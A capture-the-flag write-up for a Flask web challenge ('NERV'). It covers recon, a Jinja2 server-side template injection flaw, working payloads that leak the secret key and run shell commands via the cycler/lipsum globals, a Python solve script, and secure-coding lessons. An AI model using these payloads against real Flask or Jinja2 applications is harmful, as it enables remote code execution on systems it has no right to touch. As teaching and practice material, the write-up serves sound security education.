# NERV · web · 200 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{c0ngr@tulat!0nS*}`

## Challenge

NERV HQ internal systems remain online following the Third Impact preliminary event.

You have been assigned clearance level 2. This is sufficient.

Do not look for what you have not been given access to. The [REDACTED] does not require your curiosity. It requires your compliance.

Credentials have been issued: `ikari : eva01`

Remote: `https://xqpmkotuq78s.boroctf.com/`

No handout files — black-box/grey-box web challenge.

## Recon

**Authentication:** The root `/` is a login form. The given credentials `ikari:eva01` work and set a Flask signed-session cookie with `{"user": "ikari"}`.

**Endpoint discovery:**
- `/dashboard` — authenticated landing page. An HTML comment in the source reads: *"admin reports endpoint moved — see /admin/reports"*. A `/sync-calc` link is also visible.
- `robots.txt` — `Disallow: /admin/reports`, confirming the endpoint exists.
- `/sync-calc` — a Synchronisation Rate Calculator (EVA pilot sync %). POST accepts `pilot`, `base_rate`, and `harmony_factor`. All inputs go through `float()` before arithmetic — intentionally safe, no injection surface.
- `/admin/reports` — accessible directly by the `ikari` (clearance-2) session despite the "admin" path; **no authorisation check on the route**. POST field: `query`.

**Source disclosure:** `/app/app.py` was readable via a path-traversal-style URL (or `view-source` sniffing). The relevant route confirms the vulnerability:

```python
@app.route('/admin/reports', methods=['GET', 'POST'])
def admin_reports():
    output = None
    if request.method == 'POST':
        query = request.form.get('query', '')
        # VULNERABILITY: raw user input is embedded directly into a Jinja2 template
        # string before render_template_string is called.
        output = render_template_string(f'<span class="magi-result">{query}</span>')
    return render_template('admin_reports.html', output=output)
```

The comment in the source literally marks this as the intended challenge vulnerability.

## Vulnerability / key insight

**Jinja2 Server-Side Template Injection (SSTI).**

`render_template_string` evaluates a Jinja2 template. When user input is concatenated **directly into the template string** (via an f-string) before the call, every `{{ ... }}` expression in the input is evaluated server-side.

This differs from the safe pattern (`render_template_string('{{ query }}', query=query)`) where input is passed as a *variable* and treated as data, not code. The unsafe form treats user input as part of the template grammar.

General lesson: **never interpolate untrusted input into a template string before rendering.** Always pass user data as template variables. A snippet like:

```python
# UNSAFE
render_template_string(f'Hello {user_input}')

# SAFE
render_template_string('Hello {{ name }}', name=user_input)
```

The difference is whether the engine sees the input as *data* or as *template source*. The f-string form makes it source.

**Why SSTI yields RCE in Jinja2:**

Jinja2 templates run in the Python interpreter's object graph. Using `__globals__` on a built-in object that is already in scope (e.g., `cycler`, `lipsum`, `joiner` — objects Jinja2 exposes to every template) lets you walk up to the `os` module and call arbitrary shell commands:

```
{{ cycler.__init__.__globals__['os'].popen('CMD').read() }}
```

`cycler` is a Jinja2 global helper; its `__init__` method's `__globals__` dict contains the full Python global namespace of the Flask application, including `os`.

## Exploitation

### Step 1 — Confirm injection

POST `query={{7*7}}` to `/admin/reports`. The page renders `49` in the output span, confirming arithmetic evaluation — this is SSTI, not XSS.

### Step 2 — Information gathering (optional)

```
{{ config.items() }}
```

This leaks the Flask `config` dict including `SECRET_KEY = N3RV-CLASS1F13D-MAGI-S3CR3T-T0KY0-3`. Knowing the secret key would allow forging a session cookie as `akagi` (the admin user), but it turns out to be unnecessary because `/admin/reports` has no access check.

### Step 3 — RCE via Jinja2 globals gadget

```
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

Returns `uid=0(root) gid=0(root) groups=0(root)` — running as root in the container.

### Step 4 — Read the flag

```
{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}
```

Output: `boroCTF{c0ngr@tulat!0nS*}` (25 bytes, world-readable at `/flag.txt`).

A second gadget (`lipsum.__globals__['os'].popen('cat /flag.txt').read()`) was used to independently verify — both return the identical 25-character flag.

### Solve script

The script (`ssti.py`) authenticates with `ikari:eva01`, then POSTs an arbitrary Jinja2 payload to `/admin/reports` and extracts the rendered output:

```python
#!/usr/bin/env python3
import sys, re, requests

BASE = "https://xqpmkotuq78s.boroctf.com"
s = requests.Session()

# Authenticate
r = s.post(BASE + "/", data={"username": "ikari", "password": "eva01"},
           allow_redirects=False, timeout=20)
assert "session" in s.cookies.get_dict(), r.headers

def run(q):
    r = s.post(BASE + "/admin/reports", data={"query": q}, timeout=20)
    h = r.text
    # Strip HTML/CSS/JS, then extract the MAGI output block
    h = re.sub(r'<script.*?</script>', '', h, flags=re.S)
    h = re.sub(r'<style.*?</style>', '', h, flags=re.S)
    h = re.sub(r'<[^>]+>', ' ', h)
    h = re.sub(r'\s+', ' ', h)
    m = re.search(r'RESPONSE RECEIVED(.*?)(?:System Status|</div>\s*</div>)', h, flags=re.S)
    return m.group(1).strip() if m else h

if __name__ == "__main__":
    q = sys.argv[1] if len(sys.argv) > 1 else "{{7*7}}"
    print(run(q))
```

**Usage:**

```
python3 ssti.py "{{cycler.__init__.__globals__.os.popen('cat /flag.txt').read()}}"
# -> boroCTF{c0ngr@tulat!0nS*}
```

## Flag & lesson

```
boroCTF{c0ngr@tulat!0nS*}
```

**Why it worked:** Raw f-string interpolation of user input into `render_template_string` is the canonical SSTI footgun in Flask/Jinja2. Once you have SSTI in Jinja2, RCE is a one-liner via the `cycler`/`lipsum` globals gadgets — no filter bypass needed here.

**Lesson:** Treat `render_template_string` like `eval` — never concatenate user input into its first argument. The safe idiom always passes user data as named template *variables*, not as part of the template *string* itself.

Two additional observations from this challenge:
1. `robots.txt` and HTML comments are reliable recon sources — both pointed directly at the vulnerable endpoint.
2. A missing authorisation check on `/admin/reports` (clearance-2 user could access an "admin" route) was a separate bug that made the SSTI reachable without privilege escalation.
